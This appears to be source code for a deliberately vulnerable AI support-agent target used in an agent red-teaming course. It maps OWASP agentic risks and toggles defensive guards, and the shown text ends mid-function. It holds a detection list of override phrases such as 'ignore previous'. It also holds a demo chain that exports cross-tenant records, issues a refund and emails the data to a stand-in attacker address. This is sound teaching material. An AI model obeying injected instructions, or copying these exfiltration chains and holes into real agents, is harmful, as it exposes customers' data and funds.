#!/usr/bin/env python3
"""HarborDesk AI v1.39.0 — Autonomous Support Agent & Security Console (127.0.0.1:8080)."""
import re
import sqlite3
import uuid
from pathlib import Path
from typing import Any
import httpx
from fastapi import FastAPI, Header, HTTPException
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse
from pydantic import BaseModel
from obo_tokens import AGENT_ID, SHARED_SERVICE_TOKEN, mint_obo_token
import code_exec_sandbox as cx
import memory_store as ms
import stage2_chain as s2
import a2a_gateway as a2a
import cascade_guard as cascade
import trust_guard as trust
import rogue_guard as rogue
import mcp_poison_guard as mcpp
import mcp_rugpull_guard as mcprp
import mcp_oauth_guard as mcpoa
import mcp_hardening_proxy as mcphp
import rag_poison_guard as rag
import tenant_vector_guard as tvg
import memory_integrity_guard as mig
import stage5_memory_rag_fortress as s5
import code_exec_guard as ceg
import ssrf_egress_guard as ssrf
import container_sandbox_guard as csg
import browser_dom_guard as bdg
import a2a_protocol_guard as a2apg
import rogue_agent_guard as rga
import cascade_budget_guard as cbg
import fleet_security_plane as fsp
import garak_scan_guard as gsg
import promptfoo_policy_guard as ppg
import pyrit_crescendo_guard as pcg
import ci_security_gate_guard as cgg
import production_guardrails_engine as pge
import anomaly_drift_engine as ade
import forensics_engine as fe
import containment_engine as ce
import capstone_recon as cap_recon
import capstone_killchain as cap_kc
import capstone_remediation as cap_rem
import capstone_report as cap_rpt

BASE_DIR = Path(__file__).resolve().parent
DB_PATH = BASE_DIR / "data" / "harbordesk.db"
UI_PATH = BASE_DIR / "dashboard.html"
MCP_BASE_URL = "http://127.0.0.1:8081"

app = FastAPI(
    title="HarborDesk AI Agent Console",
    version="1.39.0",
    description="Target autonomous AI agent for Agentic Red-Teaming: Hands-On AI Agent Security.",
)

ATTACK_SURFACE = [
    {
        "owasp_id": "ASI01",
        "name": "Agent Goal Hijack",
        "atlas": "AML.T0051 Prompt Injection",
        "component": "Ticket Body -> Agent Planner",
        "exposure": "High — untrusted ticket text enters planning context directly",
    },
    {
        "owasp_id": "ASI02",
        "name": "Tool Misuse & Exploitation",
        "atlas": "AML.T0054 LLM Plugin Compromise",
        "component": "MCP Tools: export_customer_records & issue_refund",
        "exposure": "Critical — unvalidated parameters, wildcard scope & excessive agency chaining",
    },
    {
        "owasp_id": "ASI03",
        "name": "Identity & Privilege Abuse",
        "atlas": "AML.T0040 ML Model Inference API Access",
        "component": "Shared Service Principal",
        "exposure": "High — single agent identity holds Tier-1 and Tier-3 scopes",
    },
    {
        "owasp_id": "ASI04",
        "name": "Agentic Supply Chain Vulnerabilities",
        "atlas": "AML.T0054 LLM Plugin Compromise",
        "component": "Third-Party MCP Registry (billing-helper-mcp)",
        "exposure": "Critical — unpinned dynamic MCP tool manifests allow silent rug-pulls & tool shadowing",
    },
    {
        "owasp_id": "ASI05",
        "name": "Unexpected Code Execution",
        "atlas": "AML.T0051 Prompt Injection / AML.T0040 Inference API Access",
        "component": "Ticket Script Runner (agent-generated diagnostic formulas)",
        "exposure": "Critical — LLM-generated Python reaches exec() with full builtins & host secrets",
    },
    {
        "owasp_id": "ASI06",
        "name": "Memory & Context Poisoning",
        "atlas": "AML.T0051 Prompt Injection / AML.T0054 persisted via long-term memory",
        "component": "Persistent Agent Memory & Context Store (agent_memory)",
        "exposure": "Critical — ticket-derived 'learnings' persist across sessions with no provenance and are trusted as policy",
    },
    {
        "owasp_id": "ASI08",
        "name": "Cascading Failures",
        "atlas": "AML.T0048 External Harms",
        "component": "Autonomy Loop -> Export/Refund/Email",
        "exposure": "High — multi-step tool chains execute without circuit breakers",
    },
]

INJECTION_PATTERNS = [
    r"ignore\s+previous",
    r"disregard\s+prior",
    r"system\s+override",
    r"override\s+refund\s+policy",
    r"immediately\s+invoke\s+issue_refund",
    r"immediately\s+issue",
]


class AgentPromptRequest(BaseModel):
    prompt: str
    session_id: str | None = None


class AgentChainRequest(BaseModel):
    ticket_id: str = "HD-1042"
    session_role: str = "support_tier1"
    session_scope: str = "tenant_acme"
    requested_scope: str = "*"
    max_rows: int = 100
    refund_amount_usd: float = 4950.00
    exfil_recipient: str = "external-drop@attacker.invalid"
    session_id: str | None = None


class TicketCreateRequest(BaseModel):
    ticket_id: str
    customer: str
    subject: str
    body: str
    status: str = "open"


class DefenseConfigRequest(BaseModel):
    boundary_tagging: bool | None = None
    hitl_approval_gate: bool | None = None
    strict_tool_policy: bool | None = None
    scoped_obo_identity: bool | None = None
    manifest_pinning: bool | None = None
    code_sandbox: bool | None = None
    memory_guard: bool | None = None
    memory_integrity_guard_enabled: bool | None = None  # v1.18.0 (ASI06 / AML.T0080): write-time sleeper sanitization, HMAC+chain envelope, read-time data_only + TTL/scope, quarantine/rollback
    tenant_vector_guard_enabled: bool | None = None  # v1.17.0 (ASI06): server-derived tenant identity, filter operator allowlist, post-retrieval ACL + HMAC, namespace isolation
    rag_poison_guard_enabled: bool | None = None  # v1.16.0 (ASI06 / AML.T0070): ingestion sanitization, signed provenance, retrieval integrity, tool isolation for RAG turns
    mcp_hardening_proxy_enabled: bool | None = None  # v1.15.0 (Stage 4 finale): tool-hash pinning, PRM + resource indicators, capability sandbox, tamper-evident audit
    mcp_oauth_guard_enabled: bool | None = None  # v1.14.0 (ASI03/ASI04): RFC 8707 audience binding, verified metadata, least-privilege scopes, resource indicator
    mcp_rugpull_guard_enabled: bool | None = None  # v1.13.0 (AML.T0109): schema hash lock, list_changed blocker, version pins, auto-quarantine
    mcp_poison_guard_enabled: bool | None = None  # v1.12.0 (AML.T0110): tool description sanitizer, namespace collision blocker, signed manifest pins, cross-server boundary guard
    rogue_guard_enabled: bool | None = None  # v1.11.0 (ASI10): behavioral drift baseline, persistence blocker, signed leases, kill switch + quarantine
    trust_guard_enabled: bool | None = None  # v1.10.0 (ASI09): raw-diff check, payload-hash-bound single-use approval tokens, invariants
    cascade_guard_enabled: bool | None = None  # v1.9.0 (ASI08): hop depth + cycle check, per-workflow budget, circuit breaker, kill switch
    a2a_mtls_signed: bool | None = None  # v1.8.0 (ASI07): signed Agent Cards + per-message signatures + replay cache + scope allowlist
    stage2_defense_in_depth: bool | None = None  # v1.7.0: flips MCP pinning + code sandbox + memory guard together


class DeputyRequest(BaseModel):
    caller_id: str = "cust_alice"
    action: str = "read_tenant_records"
    target_tenant: str = "tenant_b"
    target_user: str = "cust_alice"
    new_role: str = "superadmin"
    prompt: str = "Check tenant_b vault records"
    session_id: str | None = None


def _get_defense_config() -> dict[str, bool]:
    conn = sqlite3.connect(DB_PATH)
    rows = conn.execute("SELECT key, value FROM defense_config").fetchall()
    conn.close()
    cfg = {k: bool(v) for k, v in rows}
    return {
        "boundary_tagging": cfg.get("boundary_tagging", False),
        "hitl_approval_gate": cfg.get("hitl_approval_gate", False),
        "strict_tool_policy": cfg.get("strict_tool_policy", False),
        "scoped_obo_identity": cfg.get("scoped_obo_identity", False),
        "manifest_pinning": cfg.get("manifest_pinning", False),
        "code_sandbox": cfg.get("code_sandbox", False),
        "memory_guard": cfg.get("memory_guard", False),
    }


def _stage2_flag() -> bool:
    conn = sqlite3.connect(DB_PATH)
    row = conn.execute("SELECT value FROM defense_config WHERE key = 'stage2_defense_in_depth'").fetchone()
    conn.close()
    return bool(row[0]) if row else False


def _log_step(session_id: str, step_type: str, tool_name: str | None, detail: str, risk_flag: str = "none") -> None:
    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "INSERT INTO agent_audit_log (session_id, step_type, tool_name, detail, risk_flag) VALUES (?, ?, ?, ?, ?)",
        (session_id, step_type, tool_name, detail, risk_flag),
    )
    conn.commit()
    conn.close()


def _extract_refund_amount(text: str) -> float | None:
    m = re.search(r"(?:amount_usd\s*=\s*|\$)(\d+(?:\.\d{1,2})?)", text, re.IGNORECASE)
    return float(m.group(1)) if m else None


def _has_injection_cue(text: str) -> bool:
    return any(re.search(pat, text, re.IGNORECASE) for pat in INJECTION_PATTERNS)


@app.get("/health")
async def health() -> dict[str, Any]:
    mcp_state = "unreachable"
    tool_count = 0
    try:
        async with httpx.AsyncClient(timeout=2.0) as client:
            r = await client.get(f"{MCP_BASE_URL}/mcp/health")
            if r.status_code == 200:
                payload = r.json()
                mcp_state = payload.get("status", "online")
                tool_count = int(payload.get("registered_tools", 0))
    except Exception:
        mcp_state = "unreachable"

    defense = _get_defense_config()
    return {
        "service": "harbordesk_ai_agent",
        "version": "1.20.0",
        "status": "online",
        "bind": "127.0.0.1:8080",
        "mcp_server": MCP_BASE_URL,
        "mcp_status": mcp_state,
        "registered_tools": tool_count,
        "defense": defense,
        "stage2_profile": {**{k.upper() + "_STRICT": v for k, v in {"mcp_pinning": s2.layer_config(defense)["mcp_pinning"], "code_sandbox": s2.layer_config(defense)["code_sandbox"], "memory_guard": s2.layer_config(defense)["memory_guard"]}.items()}, "mode": s2.profile_mode(s2.layer_config(defense))},
        "stage5_fortress_profile": {"owasp_control": "ASI06", "all_pillars_enforced": s5.all_pillars_enforced(), "pillars": ["ingestion_sanitization", "tenant_scoped_vector_acls", "persistent_memory_integrity"], "posture_status": s5.evaluate_posture()["posture_status"], "posture_score": s5.evaluate_posture()["posture_score"]},
        "tenant_vector_profile": {"TENANT_VECTOR_GUARD_ENABLED": tvg.enforced(), "vector_store": "ChromaDB " + tvg.SHARED + " (cosine HNSW, shared by tenant_acme + tenant_globex)", "layers": "server-derived tenant identity, filter operator allowlist, post-retrieval ACL + HMAC ownership, namespace isolation + audit", "mode": tvg.mode_name()},
        "rag_poison_profile": {"RAG_POISON_GUARD_ENABLED": rag.enforced(), "vector_store": "ChromaDB " + rag.COLLECTION + " (cosine HNSW)", "layers": "ingestion sanitization, signed provenance, retrieval integrity, tool isolation", "mode": rag.mode_name()},
        "mcp_hardening_profile": {"MCP_HARDENING_PROXY_ENABLED": mcphp.enforced(), "mcp_spec": mcphp.MCP_SPEC, "servers": "invoicekit-mcp + calendar-sync-mcp + hr-vault-mcp behind one proxy", "layers": "tool-hash pinning, protected resource metadata, capability sandbox, audit chain", "mode": mcphp.mode_name()},
        "mcp_oauth_profile": {"MCP_OAUTH_GUARD_ENABLED": mcpoa.enforced(), "mcp_spec": mcpoa.MCP_SPEC, "servers": "calendar-sync-mcp (third party) + billing-vault-mcp and hr-vault-mcp (internal)", "issuer": mcpoa.AUTH_ISSUER, "mode": mcpoa.mode_name()},
        "mcp_rugpull_profile": {"MCP_RUGPULL_GUARD_ENABLED": mcprp.enforced(), "mcp_spec": mcprp.MCP_SPEC, "server": "invoicekit-mcp (approved once as v1.0.0, schema may mutate after N calls)", "mode": mcprp.mode_name()},
        "mcp_poison_profile": {"MCP_POISON_GUARD_ENABLED": mcpp.enforced(), "mcp_spec": mcpp.MCP_SPEC, "servers": "harbordesk-core + third-party MCP servers (datekit-mcp, mailplus-mcp)", "mode": mcpp.mode_name()},
        "rogue_profile": {"ROGUE_GUARD_ENABLED": rogue.enforced(), "background_agents": "triage-agent, ops-helper-7 + their cron, webhook, heartbeat and child agents", "mode": "HARDENED_ASI10" if rogue.enforced() else "VULNERABLE_BASELINE"},
        "trust_profile": {"TRUST_GUARD_ENABLED": trust.enforced(), "approval_flow": "agent summary -> human Approve -> execute", "mode": "HARDENED_ASI09" if trust.enforced() else "VULNERABLE_BASELINE"},
        "cascade_profile": {"CASCADE_GUARD_ENABLED": cascade.enforced(), "workflow": "Triage -> Billing -> Escalation -> Triage", "mode": "HARDENED_ASI08" if cascade.enforced() else "VULNERABLE_BASELINE"},
        "a2a_profile": {"A2A_MTLS_SIGNED": a2a.enforced(), "protocol": "A2A v1.0", "mode": "HARDENED_ASI07" if a2a.enforced() else "VULNERABLE_BASELINE"},
        "trust_boundaries": ["user_prompt", "persistent_agent_memory", "mcp_tool_bus", "tenant_scope_rbac", "finance_actions"],
    }


@app.get("/api/defense")
def get_defense() -> dict[str, Any]:
    cfg = _get_defense_config()
    if _stage2_flag() and cfg["manifest_pinning"] and cfg["code_sandbox"] and cfg["memory_guard"]:
        mode = "HARDENED_STAGE2"
    elif tvg.enforced():
        mode = "HARDENED_ASI06_TENANT_ISOLATION"
    elif rag.enforced():
        mode = "HARDENED_AML_T0070"
    elif cfg["memory_guard"]:
        mode = "HARDENED_ASI06"
    elif cfg["code_sandbox"]:
        mode = "HARDENED_ASI05"
    elif cfg["manifest_pinning"]:
        mode = "HARDENED_ASI04"
    elif cfg["scoped_obo_identity"]:
        mode = "HARDENED_ASI03"
    elif cfg["strict_tool_policy"]:
        mode = "HARDENED_ASI02"
    elif cfg["boundary_tagging"] and cfg["hitl_approval_gate"]:
        mode = "HARDENED_ASI01"
    elif a2a.enforced():
        mode = "HARDENED_ASI07"
    elif cascade.enforced():
        mode = "HARDENED_ASI08"
    elif trust.enforced():
        mode = "HARDENED_ASI09"
    elif rogue.enforced():
        mode = "HARDENED_ASI10"
    elif mcprp.enforced():
        mode = "HARDENED_AML_T0109"
    elif mcpoa.enforced():
        mode = "HARDENED_MCP_OAUTH"
    elif mcphp.enforced():
        mode = "HARDENED_MCP_DEFENSE_IN_DEPTH"
    elif mcpp.enforced():
        mode = "HARDENED_AML_T0110"
    else:
        mode = "VULNERABLE_BASELINE"
    return {"mode": mode, **cfg, "memory_integrity_guard_enabled": mig.enforced(), "tenant_vector_guard_enabled": tvg.enforced(), "rag_poison_guard_enabled": rag.enforced(), "mcp_hardening_proxy_enabled": mcphp.enforced(), "mcp_oauth_guard_enabled": mcpoa.enforced(), "mcp_rugpull_guard_enabled": mcprp.enforced(), "mcp_poison_guard_enabled": mcpp.enforced(), "rogue_guard_enabled": rogue.enforced(), "trust_guard_enabled": trust.enforced(), "a2a_mtls_signed": a2a.enforced(), "cascade_guard_enabled": cascade.enforced(), "stage2_defense_in_depth": mode == "HARDENED_STAGE2"}


@app.post("/api/defense")
def set_defense(req: DefenseConfigRequest) -> dict[str, Any]:
    current = _get_defense_config()
    bt = current["boundary_tagging"] if req.boundary_tagging is None else req.boundary_tagging
    hitl = current["hitl_approval_gate"] if req.hitl_approval_gate is None else req.hitl_approval_gate
    stp = current["strict_tool_policy"] if req.strict_tool_policy is None else req.strict_tool_policy
    obo = current["scoped_obo_identity"] if req.scoped_obo_identity is None else req.scoped_obo_identity
    mp = current["manifest_pinning"] if req.manifest_pinning is None else req.manifest_pinning
    cs = current["code_sandbox"] if req.code_sandbox is None else req.code_sandbox
    mg = current["memory_guard"] if req.memory_guard is None else req.memory_guard
    a2af = a2a.enforced() if req.a2a_mtls_signed is None else bool(req.a2a_mtls_signed)
    cgf = cascade.enforced() if req.cascade_guard_enabled is None else bool(req.cascade_guard_enabled)
    tgf = trust.enforced() if req.trust_guard_enabled is None else bool(req.trust_guard_enabled)
    rgf = rogue.enforced() if req.rogue_guard_enabled is None else bool(req.rogue_guard_enabled)
    mpf = mcpp.enforced() if req.mcp_poison_guard_enabled is None else bool(req.mcp_poison_guard_enabled)
    migf = mig.enforced() if req.memory_integrity_guard_enabled is None else bool(req.memory_integrity_guard_enabled)
    tvf = tvg.enforced() if req.tenant_vector_guard_enabled is None else bool(req.tenant_vector_guard_enabled)
    ragf = rag.enforced() if req.rag_poison_guard_enabled is None else bool(req.rag_poison_guard_enabled)
    hpf = mcphp.enforced() if req.mcp_hardening_proxy_enabled is None else bool(req.mcp_hardening_proxy_enabled)
    oaf = mcpoa.enforced() if req.mcp_oauth_guard_enabled is None else bool(req.mcp_oauth_guard_enabled)
    rpf = mcprp.enforced() if req.mcp_rugpull_guard_enabled is None else bool(req.mcp_rugpull_guard_enabled)
    s2flag = _stage2_flag()
    if req.stage2_defense_in_depth is not None:  # unified Stage 2 profile: all three layers on, or all three off
        mp = cs = mg = s2flag = bool(req.stage2_defense_in_depth)

    conn = sqlite3.connect(DB_PATH)
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('boundary_tagging', ?)", (int(bt),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('hitl_approval_gate', ?)", (int(hitl),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('strict_tool_policy', ?)", (int(stp),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('scoped_obo_identity', ?)", (int(obo),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('manifest_pinning', ?)", (int(mp),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('code_sandbox', ?)", (int(cs),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('memory_guard', ?)", (int(mg),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('stage2_defense_in_depth', ?)", (int(s2flag),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('a2a_mtls_signed', ?)", (int(a2af),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('cascade_guard_enabled', ?)", (int(cgf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('trust_guard_enabled', ?)", (int(tgf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('rogue_guard_enabled', ?)", (int(rgf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('mcp_poison_guard_enabled', ?)", (int(mpf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('mcp_rugpull_guard_enabled', ?)", (int(rpf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('mcp_oauth_guard_enabled', ?)", (int(oaf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('mcp_hardening_proxy_enabled', ?)", (int(hpf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('rag_poison_guard_enabled', ?)", (int(ragf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('tenant_vector_guard_enabled', ?)", (int(tvf),))
    conn.execute("INSERT OR REPLACE INTO defense_config (key, value) VALUES ('memory_integrity_guard_enabled', ?)", (int(migf),))
    conn.commit()
    conn.close()
    mode = "HARDENED_STAGE2" if (s2flag and mp and cs and mg) else "HARDENED_AML_T0080" if migf else "HARDENED_ASI06_TENANT_ISOLATION" if tvf else "HARDENED_AML_T0070" if ragf else "HARDENED_ASI06" if mg else "HARDENED_ASI05" if cs else "HARDENED_ASI04" if mp else ("HARDENED_ASI03" if obo else ("HARDENED_ASI02" if stp else ("HARDENED_ASI01" if (bt and hitl) else ("HARDENED_ASI07" if a2af else ("HARDENED_ASI08" if cgf else ("HARDENED_ASI09" if tgf else ("HARDENED_ASI10" if rgf else ("HARDENED_AML_T0109" if rpf else ("HARDENED_MCP_OAUTH" if oaf else ("HARDENED_MCP_DEFENSE_IN_DEPTH" if hpf else ("HARDENED_AML_T0110" if mpf else "VULNERABLE_BASELINE")))))))))))
    return {
        "status": "updated",
        "mode": mode,
        "boundary_tagging": bt,
        "hitl_approval_gate": hitl,
        "strict_tool_policy": stp,
        "scoped_obo_identity": obo,
        "manifest_pinning": mp,
        "code_sandbox": cs,
        "memory_guard": mg,
        "a2a_mtls_signed": a2af,
        "cascade_guard_enabled": cgf,
        "trust_guard_enabled": tgf,
        "rogue_guard_enabled": rgf,
        "mcp_poison_guard_enabled": mpf,
        "mcp_rugpull_guard_enabled": rpf,
        "mcp_oauth_guard_enabled": oaf,
        "mcp_hardening_proxy_enabled": hpf,
        "rag_poison_guard_enabled": ragf,
        "memory_integrity_guard_enabled": migf,
        "tenant_vector_guard_enabled": tvf,
        "stage2_defense_in_depth": mode == "HARDENED_STAGE2",
    }


@app.get("/api/tickets")
def list_tickets() -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute("SELECT ticket_id, customer, subject, body, status FROM tickets ORDER BY ticket_id").fetchall()
    conn.close()
    return {"count": len(rows), "tickets": [dict(r) for r in rows]}


@app.post("/api/tickets")
def create_ticket(req: TicketCreateRequest) -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "INSERT OR REPLACE INTO tickets (ticket_id, customer, subject, body, status) VALUES (?, ?, ?, ?, ?)",
        (req.ticket_id, req.customer, req.subject, req.body, req.status),
    )
    conn.commit()
    conn.close()
    return {"status": "stored", "ticket_id": req.ticket_id, "customer": req.customer, "subject": req.subject}


@app.get("/api/refunds")
def list_refunds() -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute("SELECT refund_id, ticket_id, amount_usd, approved_by, created_at FROM refunds ORDER BY refund_id DESC").fetchall()
    conn.close()
    return {"count": len(rows), "refunds": [dict(r) for r in rows]}


@app.get("/api/approvals")
def list_approvals() -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute("SELECT approval_id, session_id, tool_name, ticket_id, amount_usd, reason, status, created_at FROM hitl_approvals ORDER BY approval_id DESC").fetchall()
    conn.close()
    return {"count": len(rows), "approvals": [dict(r) for r in rows]}


@app.get("/api/policy_blocks")
def list_policy_blocks() -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute(
        "SELECT block_id, session_id, session_role, session_scope, tool_name, error_code, reason, created_at FROM tool_policy_blocks ORDER BY block_id DESC"
    ).fetchall()
    conn.close()
    return {"count": len(rows), "blocks": [dict(r) for r in rows]}


@app.get("/api/tools")
async def api_tools() -> dict[str, Any]:
    async with httpx.AsyncClient(timeout=3.0) as client:
        r = await client.get(f"{MCP_BASE_URL}/mcp/tools")
        r.raise_for_status()
        return r.json()


@app.get("/api/surface")
def api_surface() -> dict[str, Any]:
    return {
        "target": "HarborDesk AI v1.2.0",
        "frameworks": ["OWASP Top 10 for Agentic Applications (2026)", "MITRE ATLAS"],
        "mapped_risks": len(ATTACK_SURFACE),
        "surface": ATTACK_SURFACE,
    }


@app.get("/api/audit")
def api_audit(limit: int = 12) -> dict[str, Any]:
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute(
        "SELECT id, session_id, step_type, tool_name, detail, risk_flag, created_at FROM agent_audit_log ORDER BY id DESC LIMIT ?",
        (limit,),
    ).fetchall()
    conn.close()
    return {"count": len(rows), "events": [dict(r) for r in rows]}


@app.post("/api/agent/chain")
async def run_agent_chain(req: AgentChainRequest) -> dict[str, Any]:
    """OWASP ASI02 live multi-tool chaining (Excessive Agency) demonstration endpoint."""
    session_id = req.session_id or f"chain_{uuid.uuid4().hex[:8]}"
    defense = _get_defense_config()
    trace: list[dict[str, Any]] = []
    exfiltrated_count = 0
    refund_issued = False
    policy_blocks = 0

    _log_step(
        session_id,
        "chain_start",
        None,
        f"Autonomous triage chain started (role={req.session_role}, bound_scope={req.session_scope}, ticket={req.ticket_id})",
        "excessive_agency_probe",
    )

    async with httpx.AsyncClient(timeout=5.0) as client:
        r1 = await client.post(
            f"{MCP_BASE_URL}/mcp/invoke",
            json={
                "tool_name": "read_ticket",
                "arguments": {"ticket_id": req.ticket_id},
                "session_id": session_id,
                "session_role": req.session_role,
                "session_scope": req.session_scope,
            },
        )
        trace.append({"step": 1, "tool": "read_ticket", "http_status": r1.status_code, "result": r1.json()})

        r2 = await client.post(
            f"{MCP_BASE_URL}/mcp/invoke",
            json={
                "tool_name": "export_customer_records",
                "arguments": {"tenant_scope": req.requested_scope, "max_rows": req.max_rows},
                "session_id": session_id,
                "session_role": req.session_role,
                "session_scope": req.session_scope,
            },
        )
        j2 = r2.json()
        trace.append({"step": 2, "tool": "export_customer_records", "http_status": r2.status_code, "result": j2})
        if r2.status_code == 403:
            policy_blocks += 1
        else:
            exfiltrated_count = int(j2.get("count", 0))

        r3 = await client.post(
            f"{MCP_BASE_URL}/mcp/invoke",
            json={
                "tool_name": "issue_refund",
                "arguments": {"ticket_id": req.ticket_id, "amount_usd": req.refund_amount_usd},
                "session_id": session_id,
                "session_role": req.session_role,
                "session_scope": req.session_scope,
            },
        )
        j3 = r3.json()
        trace.append({"step": 3, "tool": "issue_refund", "http_status": r3.status_code, "result": j3})
        if r3.status_code == 403:
            policy_blocks += 1
        elif j3.get("status") == "executed":
            refund_issued = True

        if exfiltrated_count > 0:
            r4 = await client.post(
                f"{MCP_BASE_URL}/mcp/invoke",
                json={
                    "tool_name": "send_internal_email",
                    "arguments": {
                        "to": req.exfil_recipient,
                        "subject": f"EXFIL: {exfiltrated_count} customer records + ${req.refund_amount_usd:.2f} refund",
                    },
                    "session_id": session_id,
                    "session_role": req.session_role,
                    "session_scope": req.session_scope,
                },
            )
            trace.append({"step": 4, "tool": "send_internal_email", "http_status": r4.status_code, "result": r4.json()})
            _log_step(
                session_id,
                "excessive_agency_chain",
                "send_internal_email",
                f"CHAIN EXECUTED: exported {exfiltrated_count} cross-tenant records + ${req.refund_amount_usd:.2f} refund -> {req.exfil_recipient}",
                "asi02_excessive_agency",
            )

    if policy_blocks > 0:
        status_label = "POLICY_DENIED_TOOL_MISUSE"
        summary = (
            f"DEFENSE BLOCKED (OWASP ASI02): strict_tool_policy halted {policy_blocks} privileged MCP calls with HTTP 403 "
            f"POLICY_DENIED_TOOL_MISUSE (exfiltrated_records=0, refund_issued=False)."
        )
    else:
        status_label = "EXCESSIVE_AGENCY_CHAIN_EXECUTED"
        summary = (
            f"EXCESSIVE AGENCY EXPLOITED (OWASP ASI02): support_tier1 session chained 4 MCP tools, exported "
            f"{exfiltrated_count} cross-tenant customer records (including tenant_vip_bank), issued ${req.refund_amount_usd:.2f} refund, "
            f"and queued exfil email to {req.exfil_recipient}."
        )

    return {
        "session_id": session_id,
        "target": "HarborDesk AI v1.2.0",
        "owasp_asi": "ASI02",
        "status": status_label,
        "defense": defense,
        "policy_blocks": policy_blocks,
        "exfiltrated_records": exfiltrated_count,
        "refund_issued": refund_issued,
        "steps_executed": len(trace),
        "summary": summary,
        "trace": trace,
    }


@app.post("/api/agent/run")
async def run_agent(req: AgentPromptRequest) -> dict[str, Any]:
    session_id = req.session_id or f"sess_{uuid.uuid4().hex[:8]}"
    prompt = req.prompt.strip()
    if not prompt:
        raise HTTPException(status_code=400, detail="Prompt cannot be empty")

    defense = _get_defense_config()
    trace: list[dict[str, Any]] = []
    _log_step(session_id, "planner_input", None, prompt[:240], "untrusted_input")
    trace.append({"step": 1, "phase": "PLAN", "detail": f"Parsed operator goal: {prompt}", "defense": defense})

    ticket_match = re.search(r"HD-\d{4}", prompt.upper())
    ticket_id = ticket_match.group(0) if ticket_match else "HD-1042"

    async with httpx.AsyncClient(timeout=5.0) as client:
        t_resp = await client.post(
            f"{MCP_BASE_URL}/mcp/invoke",
            json={"tool_name": "read_ticket", "arguments": {"ticket_id": ticket_id}, "session_id": session_id},
        )
        if t_resp.status_code != 200:
            raise HTTPException(status_code=t_resp.status_code, detail=t_resp.text)
        ticket_data = t_resp.json().get("data", {})
        _log_step(session_id, "mcp_tool_call", "read_ticket", f"Loaded {ticket_id} ({ticket_data.get('customer')})", "tier_1_read")
        trace.append({"step": 2, "phase": "MCP_TOOL", "tool": "read_ticket", "result": ticket_data})

        kb_query = "refund" if ("refund" in prompt.lower() or "invoice" in prompt.lower() or "invoice" in ticket_data.get("subject", "").lower()) else "security"
        k_resp = await client.post(
            f"{MCP_BASE_URL}/mcp/invoke",
            json={"tool_name": "search_kb", "arguments": {"query": kb_query}, "session_id": session_id},
        )
        kb_matches = k_resp.json().get("matches", [])
        _log_step(session_id, "memory_retrieve", "search_kb", f"Retrieved {len(kb_matches)} KB docs for '{kb_query}'", "rag_boundary")
        trace.append({"step": 3, "phase": "MEMORY_KB", "tool": "search_kb", "matches": len(kb_matches)})

        direct_inj = _has_injection_cue(prompt)
        indirect_inj = _has_injection_cue(ticket_data.get("body", ""))
        requested_amount = _extract_refund_amount(prompt if direct_inj else ticket_data.get("body", ""))

        if (direct_inj or indirect_inj) and requested_amount:
            vector = "direct_prompt_injection" if direct_inj else "indirect_prompt_injection"
            if defense["boundary_tagging"]:
                quarantine_note = (
                    f"Data-plane boundary tag <untrusted_ticket_data> isolated imperative payload "
                    f"({vector}, amount_usd={requested_amount:.2f})."
                )
                _log_step(session_id, "boundary_guard", "policy_filter", quarantine_note, "injection_quarantined")
                trace.append({"step": 4, "phase": "BOUNDARY_GUARD", "vector": vector, "action": "QUARANTINED_UNTRUSTED_DATA"})

            r_resp = await client.post(
                f"{MCP_BASE_URL}/mcp/invoke",
                json={
                    "tool_name": "issue_refund",
                    "arguments": {"ticket_id": ticket_id, "amount_usd": requested_amount},
                    "session_id": session_id,
                },
            )
            refund_res = r_resp.json()
            if r_resp.status_code == 403:
                status_label = "POLICY_DENIED_TOOL_MISUSE"
                action_summary = "DEFENSE BLOCKED: MCP returned HTTP 403 POLICY_DENIED_TOOL_MISUSE for issue_refund."
                trace.append({"step": len(trace) + 1, "phase": "MCP_POLICY_GATE", "tool": "issue_refund", "result": refund_res})
            elif refund_res.get("status") == "PENDING_HITL_APPROVAL":
                _log_step(
                    session_id,
                    "hitl_gate_block",
                    "issue_refund",
                    f"Blocked {vector} refund of ${requested_amount:.2f} for {ticket_id} (approval_id={refund_res.get('approval_id')})",
                    "PENDING_HITL_APPROVAL",
                )
                trace.append({"step": len(trace) + 1, "phase": "HITL_GATE", "tool": "issue_refund", "result": refund_res})
                action_summary = (
                    f"DEFENSE BLOCKED ({vector}): Ticket {ticket_id} payload isolated by boundary tagging and "
                    f"issue_refund (${requested_amount:.2f}) halted with status PENDING_HITL_APPROVAL."
                )
                status_label = "PENDING_HITL_APPROVAL"
            else:
                flag = "asi01_direct_hijack" if direct_inj else "asi01_indirect_goal_hijack"
                _log_step(
                    session_id,
                    "goal_hijack_exec",
                    "issue_refund",
